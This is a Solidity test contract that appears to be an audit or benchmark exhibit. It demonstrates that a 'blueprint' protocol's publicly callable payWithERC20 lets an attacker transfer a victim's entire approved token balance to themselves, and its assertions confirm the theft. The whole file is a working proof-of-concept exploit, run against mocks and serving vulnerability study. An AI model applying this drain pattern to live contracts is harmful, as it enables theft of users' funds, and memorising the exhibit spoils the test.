// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L10_r1 is ExhibitHarness {
    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 pid = keccak256(abi.encodePacked("victimProject", victim));
        blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "https://server", address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupProtocol();
        _setupVictim(victim);

        uint256 victimBal = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        bytes memory data = abi.encodeWithSignature(
            "payWithERC20(address,uint256,address,address)",
            address(mockToken),
            victimBal,
            victim,
            attacker
        );

        bool ok = _bypass("publicPayWithERC20", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, victimBal, "attacker did not receive victim tokens");
    }
}
